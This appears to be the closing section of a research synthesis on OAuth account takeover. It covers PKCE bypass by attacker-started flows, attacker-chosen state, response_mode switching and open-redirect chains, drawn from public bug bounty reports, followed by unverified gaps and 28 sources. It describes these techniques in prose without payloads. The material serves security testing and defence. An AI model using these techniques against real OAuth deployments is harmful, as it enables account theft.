1. **Initiation control defeats PKCE even when PKCE is enforced** — Trace37 (§7) and Rosén's dirty-dancing note (§10d) converge: if the attacker starts the flow (iframe/popup) they choose `code_challenge`/`state`, so PKCE and `state` both validate *the attacker's* values. This is distinct from the older downgrade family (§10g) where the server fails to enforce PKCE at all. The platform implication: bind the challenge to the registered client / request origin, don't just verify the pair matches.
2. **`state` as an attack primitive, not just a missing control** — Reddit (§8: attacker's own `state` makes the stolen code usable) and Booking.com (§1: `state` carries the open-redirect destination) both use a *present, attacker-chosen* `state`. Testing should cover attacker-supplied `state`, not only missing `state`.
3. **The credential's *second* home is the sink** — pixiv (analytics on a same-host product page), Rockstar (`Referer`), Reddit (`window.name` in a sandbox iframe), Baikar (wildcard `postMessage` from a static-domain script), Trace37 (`MessagePort` with no origin on the channel). In every case the validator was arguably "close", and the leak happened in a gadget that re-broadcast the URL.
4. **`response_type`/`response_mode` switching as a relocation primitive** — Reddit (§8) moves the credential from `web_message` (safe, expected) into the URL fragment (readable by gadgets). Any flow that accepts a response type/mode it doesn't itself use has an unexamined credential location.
5. **Exact-match `redirect_uri` is necessary but not sufficient** — #665651 (§10c) shows a correct validator losing to an open redirect on the registered host itself; RFC 9700 explicitly scopes validation to the registered URI, not the post-redirect destination.

## Gaps / not verified in sources read

- HackerOne #1861974 (pixiv) and #787160 (Rockstar): primary pages rate-limited on open ("You're sending requests too quickly"); those two cards rest on CyberSIXT summaries + field-guide/skill text. HackerOne #202781 and #1567186: primary pages opened but returned metadata/title only; bodies rest on CyberSIXT / HexBrain mirrors.
- Baikar primary writeup ("Facebook OAuth Framework Vulnerability", 1 Mar 2020): original domain no longer hosts it; card rests on secondary case studies. The filename `xd_arbiter` was **not** verified in any source read — do not cite it as established from this harvest.
- No standalone `nonce`-replay case was found in the sources read (only a methodology item). No researcher name was found in sources read for pixiv #1861974 or Rockstar #787160.
- Booking.com: the three-gap mechanism (including the `state`-carried open redirect and the Android-app exchange URI) comes from the ZeroDay Times case study, not from the Salt press release text read; the press release confirms the ATO, the Facebook social-login scope, Kayak exposure, March 2023 disclosure and remediation.
- Bounty figures: Uber #202781 $7,500 is secondary-only (HackerOne page hides the bounty); Semrush #861940 amount not disclosed in sources read; Slack #2575 amount not stated in the report text read.

## Sources read — count: 28

Counted as one source per distinct URL actually opened or whose search-result
text was read and relied on. Search-result pages that merely repeated a case
already counted (e.g. hunt-oauth skill mirrors) are counted once, under the
skill compilation.

Opened (full text read):
1. https://salt.security/press-releases/salt-security-uncovers-api-security-flaws-within-booking-com-that-allowed-full-account-takeover-issues-have-been-remediated
2. https://labs.trace37.com/blog/pkce-bypass-oauth-account-takeover/
3. https://labs.trace37.com/blog/messageport-ato/
4. https://hackerone.com/reports/861940
5. https://hackerone.com/reports/2575
6. https://hackerone.com/reports/202781 (metadata only — body not in fetched text)
7. https://hackerone.com/reports/1567186 (title only — body not in fetched text)
8. https://cybersixt.com/bounty/reports/1861974
9. https://cybersixt.com/bounty/reports/787160
10. https://cybersixt.com/bounty/reports/202781

Read via search-result text / secondary page:
11. https://zerodaytimes.com/news/booking-com-oauth-account-takeover-in-three-small-gaps-373036855acc/
12. https://zerodaytimes.com/news/facebook-oauth-bug-the-55-000-token-leak-b45ed0d6d2c4/
13. https://masimshahzad.medium.com/facebook-oauth-bug-the-55-000-token-leak-b45ed0d6d2c4
14. https://masimshahzad.medium.com/oauth-account-hijacking-the-dirty-dancing-token-leak-ef718c358d9a
15. https://hexbrainai.com/report/1567186
16. https://labs.apisec.ai/research/articles/how-oauth-actually-gets-exploited/
17. https://freedium-mirror.cfd/https://medium.com/codetodeploy/four-redirects-one-url-full-account-takeover-an-oauth-chain-autopsy-426b0f65f73f
18. https://Gill-Singh-A.github.io/field-guide/attack-surface/oauth.html
19. https://salt.security/blog/a-new-oauth-vulnerability-that-may-impact-hundreds-of-online-services
20. https://www.sentinelone.com/vulnerability-database/cve-2023-28131/
21. https://security.snyk.io/vuln/SNYK-JS-EXPO-13559201
22. https://dev.to/rxkov/oauth-20-redirecturi-open-redirect-and-pkce-observable-pre-conditions-before-exploitation-4646
23. https://sec.midnightbsd.org/advisory/goauthentik
24. https://www.assumed-breach.com/blog/oauth-redirect-uri
25. https://webverselabs-pro.com/learn/oauth/redirect_uri-manipulation
26. https://pwnversity.online/en/web/web-oauth/
27. https://logicbreaker.sh/writeup/stealing-oauth-access-tokens-via-an-open-redirect
28. hunt-oauth skill compilation (multiple mirrors, same text; representative URL https://github.com/elementalsouls/claude-bughunter/blob/HEAD/skills/hunt-oauth/SKILL.md) — used for Booking/Expo payload phrasing, Slack/pixiv/Semrush summaries, and the state/nonce methodology.

Attempted but **not** counted as read (rate-limited, no content):
- https://hackerone.com/reports/1861974 — "You're sending requests too quickly"
- https://hackerone.com/reports/787160 — "You're sending requests too quickly"

**Total sources read: 28**
